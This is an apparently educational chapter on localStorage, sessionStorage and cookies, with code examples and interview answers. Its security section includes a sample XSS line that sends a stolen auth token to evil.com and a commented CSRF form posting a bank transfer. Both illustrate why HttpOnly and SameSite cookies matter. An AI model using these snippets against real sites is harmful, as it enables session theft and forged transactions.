# 20. localStorage, sessionStorage & Cookies

## Concept Summary

Browsers provide three primary mechanisms for storing data on the client side: **localStorage**, **sessionStorage**, and **cookies**. Each serves different purposes, has different lifespans, and different security characteristics.

- **localStorage** -- persistent key-value storage scoped to the origin, surviving browser restarts.
- **sessionStorage** -- temporary key-value storage scoped to a single tab/window, cleared when the tab closes.
- **Cookies** -- small pieces of data that are **sent with every HTTP request** to the server, originally designed for server-side session management.

Understanding the differences between these three is a staple interview question and critical for making the right architectural decisions in web applications.

---

## Core Concepts

### 1. localStorage

**localStorage** provides a simple synchronous key-value store that persists indefinitely (until explicitly cleared by code or by the user clearing browser data).

**Characteristics:**
- Data has **no expiration date** -- it stays forever until removed.
- Data **persists** across browser sessions (close and reopen the browser, data is still there).
- Scoped to the **origin** (protocol + domain + port). All pages on the same origin share the same localStorage.
- Storage limit: approximately **5-10 MB** (varies by browser; Chrome allows ~5 MB, Firefox ~10 MB).
- **Synchronous API** -- read/write operations block the main thread (not an issue for small data, but avoid storing huge amounts).
- Only stores **strings** -- objects and arrays must be serialized.

```
localStorage Scope Diagram:

  https://example.com:443
    /page1  ----+
    /page2  ----|---->  SAME localStorage
    /about  ----+

  http://example.com:80
    /page1  ---------->  DIFFERENT localStorage (different protocol)

  https://sub.example.com:443
    /page1  ---------->  DIFFERENT localStorage (different subdomain)
```

**Complete API:**

```js
// ---- Setting data ----
localStorage.setItem("name", "Akshay");
localStorage.setItem("theme", "dark");
localStorage.setItem("count", "42");  // Note: even numbers must be strings

// ---- Getting data ----
localStorage.getItem("name");      // "Akshay"
localStorage.getItem("missing");   // null (key doesn't exist)

// ---- Removing data ----
localStorage.removeItem("name");   // Removes only the "name" key
localStorage.clear();              // Removes ALL keys for this origin

// ---- Other methods ----
localStorage.length;               // Number of stored key-value pairs
localStorage.key(0);               // Get the key name at index 0
localStorage.key(99);              // null (if index is out of bounds)
```

**Storing Objects and Arrays (JSON serialization):**

```js
// WRONG -- objects get converted to "[object Object]"
localStorage.setItem("user", { name: "Akshay", age: 30 });
localStorage.getItem("user"); // "[object Object]"  <-- USELESS!

// CORRECT -- use JSON.stringify and JSON.parse
const user = { name: "Akshay", age: 30, hobbies: ["coding", "reading"] };
localStorage.setItem("user", JSON.stringify(user));

const retrieved = JSON.parse(localStorage.getItem("user"));
console.log(retrieved.name);    // "Akshay"
console.log(retrieved.hobbies); // ["coding", "reading"]
```

**The `storage` Event (Cross-Tab Communication):**

```js
// This event fires on OTHER tabs/windows of the SAME origin
// when localStorage is modified. It does NOT fire on the tab
// that made the change.

window.addEventListener("storage", (event) => {
  console.log("Key changed:", event.key);
  console.log("Old value:", event.oldValue);
  console.log("New value:", event.newValue);
  console.log("URL that changed it:", event.url);
  console.log("Storage area:", event.storageArea); // localStorage or sessionStorage
});

// Tab A runs:
localStorage.setItem("theme", "dark");

// Tab B (same origin) receives the storage event:
// Key changed: "theme"
// Old value: "light"
// New value: "dark"
```

This pattern can be used for **cross-tab communication** -- for example, logging the user out of all tabs when they log out from one tab.

**Use Cases for localStorage:**
- User preferences (theme, language, font size)
- Caching API responses for offline use
- Form drafts (auto-save user input)
- Feature flags, onboarding state
- Shopping cart (non-critical, convenience)

---

### 2. sessionStorage

**sessionStorage** has the **same API** as localStorage but with a critical difference: data is scoped to the **current browser tab/window session**.

**Characteristics:**
- Data persists only for the **current session** (the life of the tab/window).
- Data is **cleared when the tab or window is closed**.
- Each tab has its **own separate sessionStorage**, even if they are on the same origin.
- **Refreshing** the page (F5) or navigating within the same tab preserves sessionStorage.
- **Restoring a closed tab** (Ctrl+Shift+T) may restore sessionStorage in some browsers.
- Opening a new tab via a link (e.g., `target="_blank"`) creates a **copy** of sessionStorage, not a shared reference. Changes in the new tab do not affect the original.
- Storage limit: approximately **5-10 MB**.

```
sessionStorage Scope Diagram:

  Tab 1: https://example.com   -->  sessionStorage A
  Tab 2: https://example.com   -->  sessionStorage B  (separate!)
  Tab 3: https://example.com   -->  sessionStorage C  (separate!)

  Each tab has its own independent sessionStorage,
  even though all tabs are on the same origin.

  Compare with localStorage:
  Tab 1: https://example.com  --+
  Tab 2: https://example.com  --|-->  SAME localStorage
  Tab 3: https://example.com  --+
```

**API (identical to localStorage):**

```js
sessionStorage.setItem("step", "2");
sessionStorage.getItem("step");        // "2"
sessionStorage.removeItem("step");
sessionStorage.clear();
sessionStorage.length;
sessionStorage.key(0);
```

**Use Cases for sessionStorage:**
- Multi-step form wizard (track which step the user is on; each tab has its own state)
- Temporary UI state (sidebar expanded/collapsed, scroll position)
- Per-tab authentication context (rare, but useful in some multi-account UIs)
- One-time notifications within a session
- Shopping cart for a single session/tab

---

### 3. Cookies

**Cookies** are the oldest client-side storage mechanism, dating back to 1994. They were designed primarily to allow servers to **store state** in the browser and have it sent back with every subsequent request.

**Characteristics:**
- **Sent with EVERY HTTP request** to the server (this is the fundamental difference!).
- Size limit: approximately **4 KB per cookie**, with a limit of ~20-50 cookies per domain.
- Can have an **expiration date** (persistent cookie) or no expiry (session cookie -- deleted when browser closes).
- Can be set by the **server** (via `Set-Cookie` response header) or by **JavaScript** (via `document.cookie`).
- Can be made **inaccessible to JavaScript** via the `HttpOnly` flag (security feature).
- The API is notoriously **ugly** -- `document.cookie` is a single concatenated string.

```
Cookie Flow Diagram:

  Browser                              Server
    |                                    |
    |--- GET /page ------------------>   |
    |                                    |
    |<-- Set-Cookie: session=abc123 --   |  (Server sets cookie)
    |                                    |
    |--- GET /api/data --------------->  |
    |    Cookie: session=abc123          |  (Browser sends cookie automatically!)
    |                                    |
    |--- GET /images/logo.png -------->  |
    |    Cookie: session=abc123          |  (Sent with EVERY request, even images!)
    |                                    |

  localStorage/sessionStorage are NEVER sent to the server automatically.
  Only cookies are attached to HTTP requests.
```

**Setting Cookies with JavaScript:**

```js
// ---- Setting a cookie ----
// Each assignment ADDS or UPDATES a single cookie (doesn't overwrite all cookies)
document.cookie = "name=Akshay";

// With attributes:
document.cookie = "name=Akshay; expires=Fri, 31 Dec 2025 23:59:59 GMT; path=/; Secure; SameSite=Strict";

// Using max-age (seconds until expiry) instead of expires:
document.cookie = "theme=dark; max-age=86400; path=/";  // Expires in 1 day (86400 seconds)

// Session cookie (no expires or max-age -- deleted when browser closes):
document.cookie = "temp=value; path=/";
```

**Reading Cookies with JavaScript:**

```js
// ---- Getting cookies ----
// document.cookie returns ALL cookies as a SINGLE semicolon-separated string
console.log(document.cookie);
// Output: "name=Akshay; theme=dark; session=abc123"

// There's no built-in way to get a single cookie. You must parse:
function getCookie(name) {
  const cookies = document.cookie.split("; ");
  for (const cookie of cookies) {
    const [key, ...valueParts] = cookie.split("=");
    if (key === name) {
      return valueParts.join("="); // Handle values that contain "="
    }
  }
  return null;
}

getCookie("name");    // "Akshay"
getCookie("missing"); // null
```

**Deleting Cookies with JavaScript:**

```js
// ---- Deleting a cookie ----
// Set the cookie with an expiration date in the past.
// The path must match the original cookie's path.
document.cookie = "name=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/";

// Or use max-age=0:
document.cookie = "name=; max-age=0; path=/";

// GOTCHA: If the cookie was set with a specific path or domain,
// you MUST specify the same path and domain when deleting it.
// Otherwise, the deletion won't work.
```

**Cookie Attributes (Important!):**

```
+------------------+--------------------------------------------------------------+
| Attribute        | Description                                                  |
+------------------+--------------------------------------------------------------+
| expires          | Date when cookie expires. Format: UTC/GMT date string.       |
|                  | If omitted, cookie is a "session cookie" (deleted on close). |
+------------------+--------------------------------------------------------------+
| max-age          | Seconds until expiry. Takes precedence over expires.         |
|                  | max-age=0 deletes the cookie. max-age=3600 = 1 hour.        |
+------------------+--------------------------------------------------------------+
| path             | URL path the cookie is valid for. path=/ means all paths.    |
|                  | path=/admin means only /admin and sub-paths.                 |
+------------------+--------------------------------------------------------------+
| domain           | Domain the cookie is valid for.                              |
|                  | domain=example.com allows subdomains too.                    |
|                  | Omitting domain restricts to exact current domain only.      |
+------------------+--------------------------------------------------------------+
| Secure           | Cookie is only sent over HTTPS connections.                  |
|                  | Prevents cookie theft over insecure HTTP.                    |
+------------------+--------------------------------------------------------------+
| HttpOnly         | Cookie is NOT accessible via JavaScript (document.cookie).   |
|                  | Only sent in HTTP requests. Prevents XSS cookie theft.       |
|                  | Can ONLY be set by the server (Set-Cookie header).           |
+------------------+--------------------------------------------------------------+
| SameSite         | Controls when cookie is sent with cross-site requests.       |
|                  |                                                              |
|                  | Strict: Cookie only sent for same-site requests.             |
|                  |   Not sent when clicking a link from another site.           |
|                  |                                                              |
|                  | Lax (default in modern browsers): Cookie sent for            |
|                  |   same-site requests AND top-level navigations from          |
|                  |   other sites (clicking a link). NOT sent for cross-site     |
|                  |   AJAX/fetch requests or image/iframe loads.                 |
|                  |                                                              |
|                  | None: Cookie always sent (even cross-site). Requires         |
|                  |   Secure attribute. Used for third-party cookies.            |
+------------------+--------------------------------------------------------------+
```

**Use Cases for Cookies:**
- **Authentication:** Session IDs and auth tokens (use `HttpOnly` + `Secure` + `SameSite`)
- **Server-side personalization:** Language preferences accessible to the server
- **Tracking:** Third-party cookies for advertising (being phased out)
- **CSRF tokens:** Anti-forgery tokens sent with form submissions

---

### 4. Comparison Table

```
+-----------------+-------------------+-------------------+------------------------+
| Feature         | localStorage      | sessionStorage    | Cookies                |
+-----------------+-------------------+-------------------+------------------------+
| Capacity        | ~5-10 MB          | ~5-10 MB          | ~4 KB per cookie       |
+-----------------+-------------------+-------------------+------------------------+
| Expiration      | Never (manual     | When tab/window   | Configurable           |
|                 | removal only)     | is closed         | (expires / max-age)    |
+-----------------+-------------------+-------------------+------------------------+
| Sent to server  | No                | No                | YES, with every        |
|                 |                   |                   | HTTP request           |
+-----------------+-------------------+-------------------+------------------------+
| Scope           | Origin            | Origin + Tab      | Origin + Path          |
|                 | (shared across    | (isolated per     | (+ domain attribute)   |
|                 | all tabs)         | tab)              |                        |
+-----------------+-------------------+-------------------+------------------------+
| Accessible from | JavaScript only   | JavaScript only   | JavaScript +           |
|                 |                   |                   | Server (HTTP headers)  |
+-----------------+-------------------+-------------------+------------------------+
| API Quality     | Clean, intuitive  | Clean, intuitive  | Ugly (string-based,    |
|                 | setItem/getItem   | setItem/getItem   | manual parsing)        |
+-----------------+-------------------+-------------------+------------------------+
| Can restrict    | No (always        | No (always        | Yes (HttpOnly flag     |
| JS access?      | accessible via JS)| accessible via JS)| blocks JS access)      |
+-----------------+-------------------+-------------------+------------------------+
| Cross-tab       | Yes (storage      | No (each tab is   | Yes (cookies are       |
| sharing         | event fires)      | isolated)         | shared across tabs)    |
+-----------------+-------------------+-------------------+------------------------+
| Data type       | Strings only      | Strings only      | Strings only           |
|                 | (JSON.stringify)  | (JSON.stringify)  | (URL encoding)         |
+-----------------+-------------------+-------------------+------------------------+
```

---

### 5. Security Considerations

```
Threat Model Diagram:

  ATTACKER (via XSS)
    |
    |--- document.cookie -----------> Can steal cookies (unless HttpOnly)
    |--- localStorage.getItem() ---> Can steal ALL localStorage data
    |--- sessionStorage.getItem() -> Can steal ALL sessionStorage data
    |
  DEFENSE:
    - HttpOnly cookies: BLOCKS JavaScript access to cookie
    - Secure cookies: Only sent over HTTPS
    - SameSite cookies: Prevents CSRF attacks
    - localStorage/sessionStorage: NO defense against XSS
```

**Rule of Thumb:**
- **NEVER** store sensitive data (passwords, credit card numbers) in localStorage or sessionStorage.
- **NEVER** store authentication tokens (JWTs, session IDs) in localStorage or sessionStorage if you can avoid it.
- **DO** use `HttpOnly` + `Secure` + `SameSite=Strict` (or `Lax`) cookies for authentication tokens.
- If you must store a token in localStorage (e.g., for SPAs), be extremely diligent about XSS prevention.

**Why localStorage is Risky for Auth Tokens:**

```js
// If an attacker injects a script (XSS), they can do this:
const token = localStorage.getItem("authToken");
// Now they send it to their server:
fetch("https://evil.com/steal?token=" + token);

// With HttpOnly cookies, JavaScript CANNOT access the cookie at all.
// The browser sends it automatically, but JS can't read it.
// Even if XSS occurs, the attacker can't extract the token.
```

**CSRF Protection with Cookies:**

```js
// Without SameSite, if a user is logged in on bank.com
// and visits evil.com, evil.com can make requests to bank.com
// and the browser will automatically attach the cookie!

// evil.com page:
// <form action="https://bank.com/transfer" method="POST">
//   <input name="amount" value="10000">
//   <input name="to" value="attacker">
// </form>
// <script>document.forms[0].submit()</script>

// SameSite=Strict prevents this entirely.
// SameSite=Lax prevents it for POST requests but allows GET navigations.
```

---

### 6. Decision Framework: When to Use What

```
Decision Tree:

  Does the data need to be sent to the server?
    |
    +-- YES --> Use Cookies
    |            |
    |            +-- Is it sensitive (auth token)?
    |                 +-- YES --> HttpOnly + Secure + SameSite cookie
    |                 +-- NO  --> Regular cookie with appropriate attributes
    |
    +-- NO --> Does the data need to persist across sessions?
               |
               +-- YES --> Use localStorage
               |            (user preferences, cached data, drafts)
               |
               +-- NO --> Does the data need to be isolated per tab?
                           |
                           +-- YES --> Use sessionStorage
                           |            (multi-step form, temp state)
                           |
                           +-- NO --> Use localStorage
                                      (simpler, persists longer)
```

---

## Code Examples

### Example 1: Basic localStorage CRUD

```js
// CREATE / UPDATE
localStorage.setItem("username", "Akshay");
localStorage.setItem("language", "en");
localStorage.setItem("visits", "1");

// READ
console.log(localStorage.getItem("username")); // "Akshay"
console.log(localStorage.getItem("nonexistent")); // null

// UPDATE (same as create -- overwrites)
const visits = parseInt(localStorage.getItem("visits"), 10);
localStorage.setItem("visits", String(visits + 1));
console.log(localStorage.getItem("visits")); // "2"

// DELETE (single key)
localStorage.removeItem("language");
console.log(localStorage.getItem("language")); // null

// DELETE ALL
localStorage.clear();
console.log(localStorage.length); // 0
```

### Example 2: Storing Complex Data

```js
// Arrays
const cart = ["item1", "item2", "item3"];
localStorage.setItem("cart", JSON.stringify(cart));
const savedCart = JSON.parse(localStorage.getItem("cart"));
console.log(savedCart); // ["item1", "item2", "item3"]
console.log(Array.isArray(savedCart)); // true

// Nested objects
const settings = {
  theme: "dark",
  notifications: { email: true, push: false },
  lastLogin: new Date().toISOString(),
};
localStorage.setItem("settings", JSON.stringify(settings));
const savedSettings = JSON.parse(localStorage.getItem("settings"));
console.log(savedSettings.notifications.email); // true

// GOTCHA: Dates become strings after JSON round-trip
console.log(typeof savedSettings.lastLogin); // "string", NOT a Date object
// You must manually convert: new Date(savedSettings.lastLogin)

// GOTCHA: Functions, undefined, Symbol are lost in JSON serialization
const obj = { fn: () => {}, val: undefined, sym: Symbol("id"), num: 42 };
localStorage.setItem("obj", JSON.stringify(obj));
console.log(JSON.parse(localStorage.getItem("obj")));
// { num: 42 }  <-- fn, val, and sym are GONE!
```

### Example 3: Safe localStorage Wrapper with Error Handling

```js
const storage = {
  set(key, value) {
    try {
      localStorage.setItem(key, JSON.stringify(value));
      return true;
    } catch (e) {
      // QuotaExceededError -- storage is full
      if (e.name === "QuotaExceededError") {
        console.error("localStorage is full! Cannot save:", key);
      }
      return false;
    }
  },

  get(key, defaultValue = null) {
    try {
      const item = localStorage.getItem(key);
      return item !== null ? JSON.parse(item) : defaultValue;
    } catch (e) {
      // JSON.parse failed -- corrupted data
      console.error("Failed to parse localStorage key:", key);
      return defaultValue;
    }
  },

  remove(key) {
    localStorage.removeItem(key);
  },

  clear() {
    localStorage.clear();
  },
};

// Usage:
storage.set("user", { name: "Akshay", age: 30 });
const user = storage.get("user");          // { name: "Akshay", age: 30 }
const missing = storage.get("x", "default"); // "default"
```

### Example 4: Cross-Tab Communication via `storage` Event

```js
// TAB A -- sender
function broadcastLogout() {
  localStorage.setItem("auth_event", JSON.stringify({
    type: "LOGOUT",
    timestamp: Date.now(),
  }));
  // Clean up immediately (we only care about the event, not the value)
  localStorage.removeItem("auth_event");
}

// TAB B -- listener
window.addEventListener("storage", (event) => {
  if (event.key === "auth_event" && event.newValue) {
    const data = JSON.parse(event.newValue);
    if (data.type === "LOGOUT") {
      // Redirect to login page in this tab too
      console.log("User logged out in another tab, redirecting...");
      window.location.href = "/login";
    }
  }
});

// NOTE: The storage event only fires on OTHER tabs/windows.
// The tab that made the change does NOT receive the event.
// sessionStorage does NOT trigger the storage event across tabs
// (because each tab has its own sessionStorage).
```

### Example 5: sessionStorage for Multi-Step Form

```js
// Step 1: Personal Info
function saveStep1(data) {
  sessionStorage.setItem("form_step", "1");
  sessionStorage.setItem("form_personal", JSON.stringify(data));
}

// Step 2: Address
function saveStep2(data) {
  sessionStorage.setItem("form_step", "2");
  sessionStorage.setItem("form_address", JSON.stringify(data));
}

// Step 3: Submit -- combine all data
function submitForm() {
  const personal = JSON.parse(sessionStorage.getItem("form_personal"));
  const address = JSON.parse(sessionStorage.getItem("form_address"));

  const fullData = { ...personal, ...address };
  console.log("Submitting:", fullData);

  // After successful submission, clean up
  sessionStorage.removeItem("form_step");
  sessionStorage.removeItem("form_personal");
  sessionStorage.removeItem("form_address");
}

// If user refreshes the page, they can resume from their current step:
function getCurrentStep() {
  return parseInt(sessionStorage.getItem("form_step") || "0", 10);
}

// If user opens a new tab, they start fresh (sessionStorage is per-tab).
// This prevents confusion when user has multiple form instances open.
```

### Example 6: Cookie Helper Functions

```js
// Setting a cookie with all attributes
function setCookie(name, value, days, options = {}) {
  let cookie = `${encodeURIComponent(name)}=${encodeURIComponent(value)}`;

  if (days) {
    const expires = new Date(Date.now() + days * 864e5).toUTCString();
    cookie += `; expires=${expires}`;
  }

  cookie += `; path=${options.path || "/"}`;

  if (options.domain) cookie += `; domain=${options.domain}`;
  if (options.secure) cookie += "; Secure";
  if (options.sameSite) cookie += `; SameSite=${options.sameSite}`;

  document.cookie = cookie;
}

// Getting a specific cookie
function getCookie(name) {
  const match = document.cookie
    .split("; ")
    .find((row) => row.startsWith(encodeURIComponent(name) + "="));

  return match ? decodeURIComponent(match.split("=").slice(1).join("=")) : null;
}

// Deleting a cookie
function deleteCookie(name, path = "/") {
  document.cookie = `${encodeURIComponent(name)}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=${path}`;
}

// Usage:
setCookie("theme", "dark", 365, { secure: true, sameSite: "Lax" });
console.log(getCookie("theme")); // "dark"
deleteCookie("theme");
console.log(getCookie("theme")); // null
```

### Example 7: Tricky -- Storage Quota and Private Browsing

```js
// Detecting available storage:
function isStorageAvailable(type) {
  try {
    const storage = window[type];
    const testKey = "__storage_test__";
    storage.setItem(testKey, "test");
    storage.removeItem(testKey);
    return true;
  } catch (e) {
    // In private/incognito mode, some browsers:
    //   - Safari (old): throws QuotaExceededError with 0 quota
    //   - Others: may have reduced quota or throw errors
    return false;
  }
}

console.log(isStorageAvailable("localStorage"));    // true (usually)
console.log(isStorageAvailable("sessionStorage"));  // true (usually)

// GOTCHA in older Safari Private Browsing:
// localStorage.setItem() would throw immediately
// because the quota was 0. Modern Safari fixed this
// (private mode now allows localStorage with data cleared on close).
```

---

## Edge Cases & Gotchas

1. **localStorage only stores strings.**
   Forgetting `JSON.stringify` results in `"[object Object]"` being stored. Forgetting `JSON.parse` results in a string being returned instead of an object.

2. **`localStorage.getItem()` returns `null`, not `undefined`.**
   If a key does not exist, `getItem` returns `null`. Be careful with falsy checks:
   ```js
   // Bug: This treats stored "0" or "" as missing
   if (!localStorage.getItem("count")) { /* ... */ }
   // Fix: Explicitly check for null
   if (localStorage.getItem("count") === null) { /* ... */ }
   ```

3. **Cookies are sent with EVERY request, including images, CSS, JS files.**
   This adds overhead to every HTTP request. If you store 4 KB of cookies, every single request to your domain carries an extra 4 KB. This is why you should use a cookie-free domain (e.g., a CDN) for static assets.

4. **`document.cookie` assignment does not overwrite all cookies.**
   Unlike most JavaScript property assignments, `document.cookie = "name=value"` APPENDS or updates a single cookie. It does not replace the entire cookie string. Reading `document.cookie` returns all cookies as one concatenated string.

5. **sessionStorage and new tabs:**
   If a page opens a link with `target="_blank"`, the new tab gets a **copy** of the sessionStorage at that moment. Subsequent changes in either tab are independent. This copy behavior does not apply when the user manually opens a new tab and navigates.

6. **`storage` event does NOT fire on the tab that made the change.**
   This catches many developers off guard. Only other tabs on the same origin receive the event.

7. **HttpOnly cookies cannot be set or read via JavaScript.**
   If you try `document.cookie` and do not see a cookie that you know exists, it is likely `HttpOnly`. This is intentional -- it protects the cookie from XSS attacks.

8. **Third-party cookies are being phased out.**
   Chrome and other browsers are blocking third-party cookies (cookies set by a different domain than the one in the address bar). This affects analytics, advertising, and cross-site tracking. Alternatives include the Privacy Sandbox APIs and first-party data strategies.

9. **Storage limits vary by browser and are per-origin, not per-page.**
   Two pages on the same origin share the same 5-10 MB quota. If one page uses 4 MB, the other only has 1-6 MB left.

10. **Synchronous nature of localStorage.**
    `localStorage.setItem` and `getItem` are synchronous and block the main thread while reading/writing to disk. For large amounts of data, consider using the asynchronous **IndexedDB** API instead.

---

## Interview Questions with Model Answers

### Q1: What is the difference between localStorage, sessionStorage, and cookies?

**Model Answer:**

All three are client-side storage mechanisms, but they differ in several key ways:

**Lifespan:** localStorage persists indefinitely until explicitly cleared. sessionStorage exists only for the duration of the tab or window -- closing it clears the data. Cookies can be configured with an expiration date (`expires` or `max-age`); without one, they are session cookies deleted when the browser closes.

**Server communication:** The most critical difference is that cookies are automatically sent with **every HTTP request** to the matching domain. localStorage and sessionStorage are never sent to the server automatically -- you must explicitly read and include them (e.g., in request headers using JavaScript).

**Size:** localStorage and sessionStorage can store approximately 5-10 MB. Cookies are limited to about 4 KB each.

**Scope:** localStorage is shared across all tabs and windows on the same origin. sessionStorage is isolated to a single tab. Cookies are scoped by domain and path and are shared across tabs.

**JavaScript access:** localStorage and sessionStorage are always accessible via JavaScript. Cookies can be made inaccessible to JavaScript using the `HttpOnly` flag, which is critical for security.

---

### Q2: How would you securely store authentication tokens in the browser?

**Model Answer:**

The most secure approach is to store authentication tokens in **HttpOnly, Secure, SameSite cookies** set by the server via the `Set-Cookie` response header.

- **HttpOnly** prevents JavaScript from accessing the cookie, which means even if an XSS attack occurs, the attacker cannot steal the token via `document.cookie`.
- **Secure** ensures the cookie is only transmitted over HTTPS, preventing interception over insecure connections.
- **SameSite=Strict** (or **Lax**) prevents the cookie from being sent with cross-origin requests, mitigating CSRF attacks.

Storing tokens in **localStorage is risky** because any XSS vulnerability gives the attacker full access to read the token. Similarly, sessionStorage is equally vulnerable to XSS.

If you must use localStorage (common in SPAs that communicate with third-party or cross-origin APIs), you should implement rigorous XSS prevention: Content Security Policy headers, input sanitization, output encoding, and keep the token's lifetime short with refresh token rotation.

A hybrid approach is to use a short-lived access token in memory (JavaScript variable) and a long-lived refresh token in an HttpOnly cookie. When the access token expires, the refresh token cookie is sent to the server to get a new access token.

---

### Q3: How does the `storage` event work and what can you use it for?

**Model Answer:**

The `storage` event fires on the `window` object when a change is made to localStorage (or sessionStorage, though cross-tab sessionStorage events are not useful since each tab has separate storage). The key behavior is that the event fires on **other** tabs and windows of the same origin -- it does NOT fire on the tab that made the change.

The event object contains: `key` (which key was changed), `oldValue`, `newValue`, `url` (the URL of the page that made the change), and `storageArea` (reference to the Storage object).

Practical use cases include:
- **Cross-tab logout:** When a user logs out in one tab, broadcast this to all other tabs so they redirect to the login page.
- **Real-time sync:** Keep a shopping cart or notification count in sync across tabs.
- **Theme synchronization:** When the user changes the theme in one tab, update all other tabs immediately.

```js
// Example: Sync theme across tabs
window.addEventListener("storage", (e) => {
  if (e.key === "theme") {
    document.body.className = e.newValue; // "dark" or "light"
  }
});
```

---

### Q4: What are the SameSite cookie options and why do they matter?

**Model Answer:**

The `SameSite` attribute controls whether a cookie is sent with cross-site requests, and it is a key defense against **CSRF (Cross-Site Request Forgery)** attacks.

**SameSite=Strict:** The cookie is only sent when the request originates from the same site. If a user clicks a link to your site from another website, the cookie will NOT be sent on that initial navigation. This is the most secure option but can cause usability issues (e.g., user appears logged out when clicking a link from an email).

**SameSite=Lax** (now the default in most modern browsers): The cookie is sent for same-site requests AND for top-level navigations (like clicking a link) from other sites, but only for safe HTTP methods (GET). Cross-site POST requests, iframes, and AJAX calls do NOT include the cookie. This balances security with usability.

**SameSite=None:** The cookie is sent with all requests, including cross-site. This is required for legitimate third-party cookie use cases (like embedded widgets or SSO). The `Secure` attribute must also be set when using `SameSite=None`.

They matter because without SameSite protection, a malicious website could trick a user's browser into making authenticated requests to a target site (CSRF). For example, a hidden form on `evil.com` could POST to `bank.com/transfer`, and if the user is logged in, the browser would automatically include the `bank.com` cookie, making the request appear legitimate.

---

### Q5: Can you explain when you would prefer IndexedDB over localStorage?

**Model Answer:**

IndexedDB should be preferred over localStorage when:

1. **Large data sets:** localStorage is limited to about 5-10 MB. IndexedDB can store hundreds of megabytes or more (browser prompts the user if storage exceeds certain thresholds).

2. **Structured data with querying needs:** IndexedDB is a full NoSQL database with indexes, key ranges, and cursors. If you need to search, filter, or sort data, IndexedDB is far more capable than manually parsing JSON strings from localStorage.

3. **Performance with large data:** localStorage is synchronous and blocks the main thread. Reading or writing large amounts of data causes UI jank. IndexedDB is asynchronous (uses callbacks or can be wrapped in Promises), so it does not block the main thread.

4. **Binary data storage:** IndexedDB can store Blobs, ArrayBuffers, and Files directly. localStorage can only store strings, so binary data would need base64 encoding (which increases size by ~33%).

5. **Offline-first applications:** Service workers can access IndexedDB (but not localStorage), making it the right choice for PWA offline data caching.

Use localStorage for simple, small key-value pairs (preferences, feature flags) where the synchronous API and simplicity are beneficial.

---

## Key Takeaways

- **localStorage** persists forever, is shared across all tabs on the same origin, and stores up to ~5-10 MB. Use it for user preferences, cached data, and anything that should survive browser restarts.
- **sessionStorage** is identical in API but scoped to a single tab and cleared when the tab closes. Use it for temporary, per-tab state like multi-step forms.
- **Cookies** are the only client-side storage sent to the server with every HTTP request. They are size-limited (~4 KB) but support server-side access and security attributes like `HttpOnly`, `Secure`, and `SameSite`.
- **All three only store strings.** Use `JSON.stringify`/`JSON.parse` for objects in localStorage/sessionStorage, and URL encoding for cookies.
- **Never store sensitive data in localStorage or sessionStorage** -- they are fully accessible to any JavaScript running on the page (XSS risk).
- **Use HttpOnly + Secure + SameSite cookies for authentication tokens.** This is the most secure client-side storage for auth.
- **The `storage` event enables cross-tab communication** via localStorage, firing on all other tabs of the same origin when a value changes.
- **Cookies add overhead to every HTTP request** to the matching domain. Minimize cookie size and use cookie-free domains for static assets.
- **`document.cookie` does not overwrite all cookies** on assignment -- it adds/updates one cookie at a time. Reading returns all cookies as one string.
- **For large or complex data, consider IndexedDB** instead of localStorage. It offers async access, structured storage, indexing, and much larger capacity.
